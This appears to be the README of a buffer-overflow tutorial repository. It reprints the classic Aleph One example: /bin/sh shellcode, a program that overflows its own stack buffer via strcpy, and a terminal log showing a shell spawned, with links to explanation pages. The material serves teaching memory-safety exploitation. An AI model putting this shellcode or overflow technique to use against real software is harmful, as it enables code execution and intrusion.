# Welcome to the Buffer Overflow!

# Writing the first exploit
```c
// overflow1.c

char shellcode[] = 
    "\xeb\x1f\x5e\x89\x76\x08\x31\xc0\x88\x46\x07\x89\x46\x0c\xb0\x0b" 
    "\x89\xf3\x8d\x4e\x08\x8d\x56\x0c\xcd\x80\x31\xdb\x89\xd8\x40\xcd" 
    "\x80\xe8\xdc\xff\xff\xff/bin/sh";

char large_string[128];

void main() {
    char buffer[96];
    int i;
    long *long_ptr = (long *) large_string;
    for (i = 0; i < 32; i++) 
        *(long_ptr + i) = (int) buffer;

    for (i = 0; i < strlen(shellcode); i++) 
        large_string[i] = shellcode[i];

    strcpy(buffer,large_string); 
    }

==========================================================
[aleph1]$ gcc -o overflow1 overflow1.c 
[aleph1]$ ./overflow1
$ exit // successfully spawn a shell
exit
[aleph1]$
==========================================================
```
### [General Explanation](https://github.com/kkli08/Buffer-Overflow/wiki/First-Exploit-General-Explanation)
### [Q & A](https://github.com/kkli08/Buffer-Overflow/wiki/First-Exploit-Q&A)




